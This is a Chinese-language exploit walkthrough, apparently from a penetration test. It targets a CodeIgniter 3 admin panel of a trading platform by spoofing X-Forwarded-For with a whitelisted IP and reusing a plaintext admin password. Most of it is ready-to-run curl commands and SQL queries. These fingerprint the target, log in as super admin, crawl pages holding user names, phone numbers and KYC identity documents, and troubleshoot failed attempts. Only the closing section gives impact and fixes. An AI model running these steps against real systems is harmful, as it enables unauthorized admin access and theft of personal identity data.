# CI3 管理后台：伪造 X-Forwarded-For 绕过 IP 白名单 + 复用明文口令取得超级管理员

适用范围：CodeIgniter 3 自研管理后台（路由形如 `/index.php/admin/<controller>/<action>`，会话 Cookie `ci_sessions`，后台登录页 `/index.php/admin/login`），其"来源 IP 白名单"取自数据库表（本例 `ipcheck`），并且后台口令比对为 `md5(用户提交值) == 库中 admin.password`。

## 1. 指纹（先确认打的是同一类实现）

```bash
H='https://<target>'
curl -sk --noproxy '*' -D - -o /dev/null "$H/index.php/admin/login"   # 200，登录表单含 name=username/password/login
curl -sk --noproxy '*' -D - -o /dev/null "$H/index.php/admin/dashboard"  # 未登录 → 307 Location: /admin/login（阴性基线）
```
- 响应头见 `X-Powered-By: PHP/*`、`Set-Cookie: ci_sessions=...`（40 hex）→ CI3 默认会话。
- 后台页面 `<title>... - <站点名></title>`，登录成功页正文含 `Super Admin`、`Logout`、完整 admin 菜单。

## 2. 前置情报（两个必要条件）

1. **一条真实存在于白名单表里的 IPv4**：`SELECT ip_address FROM <db>.ipcheck`（本例 784 行，其中一行 `49.204.226.15`）。**必须逐值命中**——随便填一个 XFF 不成立（见 §4 的 C/D 对照）。
2. **admin 的明文口令**：`SELECT username,password FROM <db>.admin` 得到的是 32 位 md5；服务端比对语义是 `md5(提交值)==库值`，因此要提交**明文**，直接提交那串 md5 会失败（§4 的 E 对照）。取库途径按目标实际暴露面走（本例为同源 `/adminer.php` 只读查询，属独立暴露面，不在本条范围内）。

## 3. 复现步骤（4 步，全部 curl `-sk --noproxy '*'` 直连源站）

> 走平台 mitm / 中间代理会改写响应或注入拦截页，是本类目标最常见的"全阴性假结论"来源。

```bash
H='https://<target>'; WL='<whitelist-ip>'; U='admin'; P='<plaintext-password>'

# ① 阴性基线（必做）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}|%{size_download}\n' \
  -D - "$H/index.php/admin/dashboard"          # 期望 307 → /admin/login

# ② 决定性登录：全新 cookie jar，带白名单 XFF + 明文口令
curl -sk --noproxy '*' -c jar -b jar -D login.h -o /dev/null -w '%{http_code}|%{size_download}\n' \
  -H "X-Forwarded-For: $WL" -X POST "$H/index.php/admin/login" \
  --data-urlencode "username=$U" --data-urlencode "password=$P" --data-urlencode 'login=login'
# 期望：303 See Other + Set-Cookie: ci_sessions=<40hex>

# ③ 进后台：同一 cookie + 同一 XFF（两者缺一不可）
curl -sk --noproxy '*' -b jar -c jar -H "X-Forwarded-For: $WL" -o dash.html \
  -w '%{http_code}|%{size_download}\n' "$H/index.php/admin/dashboard"
# 期望：200 + 体积与登录页差一个量级（本例 47721B），正文含 Super Admin / Trading Admin Panel / 59 个 admin 菜单链接

# ④ 内页抽样：必须都是真实数据页，不是静态壳
for p in users/ employees/ settings/ change/ kyc/view/1 withdraw/?status=Pending banners/ offers/ blogs/ notifications/; do
  curl -sk --noproxy '*' -b jar -H "X-Forwarded-For: $WL" -o /dev/null \
    -w "$p %{http_code}|%{size_download}\n" "$H/index.php/admin/$p"
done
```

判据：③ 必须 200；④ 中 `users/` 页内应有全站用户总数与逐行真实姓名/邮箱/手机/推荐码，`kyc/view/<id>` 应有证件号与证件照——出现真实业务数据才算取得数据面权限。

## 4. 四态互斥对照（判定"这是真的认证逻辑，不是固定文案/纯头伪造"）

| # | 条件 | 期望结果 | 说明 |
|---|---|---|---|
| A | 正确明文口令 + 白名单 XFF | 303，会话 data 含 `table\|s:5:"admin"`、`id\|s:1:"1"`、`success_message`；dashboard 200 | 成立 |
| B | **错误**口令 + 白名单 XFF | 303，会话只有 `error_message: '' , 'Invalid username or password'`；dashboard 307 | 证明不是"带 XFF 就放行" |
| C | 正确口令 + **不带** XFF | 303，会话 data = `flashdata: {type: danger, message: "... Access Denied"}` | 证明白名单门真实存在 |
| D | 正确口令 + **非白名单** XFF | 同 C：Access Denied | 证明按 ipcheck 逐值比对，不是"任意 XFF" |
| E | 提交 32 位 md5 串当口令 + 白名单 XFF | 303，`Invalid username or password` | 证明比对语义是 `md5(输入)==库值` |

反向对照（关键）：**同一个已认证 cookie，去掉 XFF 立刻 307**。说明白名单守卫是**逐请求**执行的，不是一次性发卡——脚本里每一次请求都要带 XFF。

## 5. 服务端会话/审计侧铁证（有库读权限时补这一层，排除客户端伪造 cookie）

```sql
-- CI3 默认会话表
SELECT id,timestamp,data FROM <db>.ci_sessions WHERE id='<40hex>';
-- 成功：__ci_last_regenerate|i:<ts>;id|s:1:"1";table|s:5:"admin";success_message|...
-- 失败：只有 error_message 或 flashdata(type=danger) → 无 table=admin

SELECT * FROM <db>.logs WHERE id > <baseline>;
-- 成功登录会新增一行：user_table=admin, user_id=1, status=1
```
`table=admin` 写进服务端会话，是"通过了认证逻辑"的决定性证据；仅凭 Set-Cookie 不能定论。

## 6. 失败/降级原因（按出现频率排序）

| 现象 | 原因 / 处置 |
|---|---|
| 全程 000 / TLS EOF / 返回被改写的 HTML | 走了平台 mitm 或本机代理 → 必须 `--noproxy '*'`（必要时 `--resolve` 钉源站 IP） |
| dashboard 恒 307、会话是 `Access Denied` | XFF 未带 / 值不在 ipcheck 表 → 回库核对精确值（注意首尾空格、是否 IPv6、是否只是网段行） |
| 会话是 `Invalid username or password` | XFF 对了但口令错：确认提交的是**明文**而非库里的 32 位 md5；确认用户名大小写 |
| 登录 303 但 dashboard 仍 307 | 只发了 cookie 没带 XFF（守卫逐请求生效）；或换了 cookie jar 导致 sess id 变了 |
| 带 XFF 仍 403/401 | 前置层（nginx/Azure 前端/WAF）也在校验，需先确认打到的是应用而不是边缘 |
| dashboard 200 但正文是登录页/壳页 | 假阳性：核对 `<title>`、正文 `Super Admin`、以及内页是否含真实数据 |
| 全端口/全站都正常但后台 404 | 后台路径不是 `/index.php/admin/`，先从 `application/views` 或菜单链接确认实际前缀 |

## 7. 影响与修复

影响：零网络位置前置条件即可取得交易平台超级管理员全功能访问——全站用户档案（本例 6.8 万+ 条实名/邮箱/手机）、KYC 证件（Aadhaar/PAN/证件照）、提现审核、后台设置（含文件上传位）、数据库下载入口等。

修复：
1. 白名单只允许取自**可信代理链**（如 Azure App Service 的 `X-Client-IP`/`X-Azure-...`，或前置信封的 remote_addr），并对 `X-Forwarded-For` 做"从右向左取第一个非可信跳"的严格解析；绝不要把客户端可控头直接当来源 IP。
2. 后台口令不要用无盐 md5；改 `password_hash()/password_verify()`，并强制轮换已泄露口令。
3. 白名单+口令两层都失效时，至少保留后台二次认证（TOTP）与后台操作审计告警。